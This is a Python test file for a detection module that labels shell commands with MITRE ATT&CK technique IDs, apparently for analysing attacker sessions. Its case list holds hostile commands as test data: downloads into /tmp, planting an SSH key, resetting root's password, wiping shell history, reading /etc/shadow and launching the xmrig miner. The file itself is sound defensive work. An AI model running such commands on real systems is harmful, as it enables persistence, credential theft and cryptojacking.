"""Rule cases for analysis/mitre.py: one positive per rule, near misses, odd inputs."""
import time

import numpy as np
import pandas as pd
import pytest

from analysis import mitre
from analysis.report import _TECH

CASES = [
    # positives
    ("uname -a", ["T1082"]),
    ("free -m", ["T1082"]),
    ("cat /proc/cpuinfo | grep name | wc -l", ["T1082"]),
    ("cd /tmp && wget http://x/y", ["T1105"]),
    ("/usr/bin/curl -O http://x/y", ["T1105"]),
    ("chattr -ia .ssh", ["T1222.002"]),
    ("crontab -e", ["T1053.003"]),
    ("echo ssh-rsa AAAA >> ~/.ssh/authorized_keys", ["T1098.004"]),
    ('echo "root:pw"|chpasswd', ["T1098"]),
    ("unset HISTFILE", ["T1070.003"]),
    ("rm -rf ~/.bash_history", ["T1070.003"]),
    ("cat /etc/shadow", ["T1003.008"]),
    ("./xmrig -o stratum+tcp://pool:3333", ["T1496.001"]),
    ("scp -t /bin/abc", ["T1105"]),
    ("LC_ALL=C top -bn1", ["T1057"]),
    ("ps aux", ["T1057"]),
    ('echo -e "\\x68\\x69"', ["T1497.001"]),
    ("echo hi", ["T1059.004"]),
    # near misses
    ("cat /etc/passwd", ["T1003.008"]),
    ("curl http://x/df/a", ["T1105"]),
    ("apt-get install libcurl4", []),
    ("sh wget.sh", []),
    ("echo curling", ["T1059.004"]),  # no T1105: curl is not a word here
    ("UNAME -a", []),
    ("cat ~/.bash_history", []),
    ("crontab -l", []),
    ("ls /etc/cron.d", []),
    ('echo -e "hello"', []),
    ("echo hello world", []),
    ("pkill -9 xmrig", []),
    ("pkill -f xmrig", []),
    ("pkill xmrig", []),
    ("pgrep xmrig", []),
    ("./kill.sh; ./xmrig", ["T1496.001"]),
    ("killall xmrig", []),
    ("killall -9 xmrig", []),
    ("pkill  -f /tmp/xmrig", []),
    ("kill $(pidof xmrig)", []),
    ("pkill xmrig; ./xmrig -o x", ["T1496.001"]),
    ("nohup ./xmrig", ["T1496.001"]),
    ("scp -f /tmp/x", []),
    ("scp -qt /bin/abc", ["T1105"]),
    ("lsps", []),
    ("/bin/ps aux", ["T1057"]),
    ("wget http://x/top", ["T1105"]),
    ("cd /tmp/ps", []),
    ("echo ok\nrm x", []),
    ('echo -e "\\x7f\\x45\\x4c\\x46" >> .s', []),
    # intended overlap
    ("chmod 600 ~/.ssh/authorized_keys", ["T1098.004", "T1222.002"]),
]


@pytest.mark.parametrize("cmd,expected", CASES)
def test_rule_cases(cmd, expected):
    assert mitre.techniques([cmd]) == expected


def test_odd_inputs():
    for bad in (None, float("nan"), pd.NA, "uname"):
        assert mitre.techniques(bad) == []
    assert mitre.techniques(np.array(["uname"], dtype=object)) == ["T1082"]
    assert mitre.techniques([None, 1.5, b"uname", "uname"]) == ["T1082"]


def test_long_command_is_linear():
    for cmd in ("rm " * 350_000, ">" * 1_000_000):
        t = time.perf_counter()
        mitre.techniques([cmd])
        assert time.perf_counter() - t < 10


def test_rule_table():
    assert all(_TECH.fullmatch(tid) for _, tid, _ in mitre.RULES)
    assert mitre.techniques(["XMRIG"]) == ["T1496.001"]
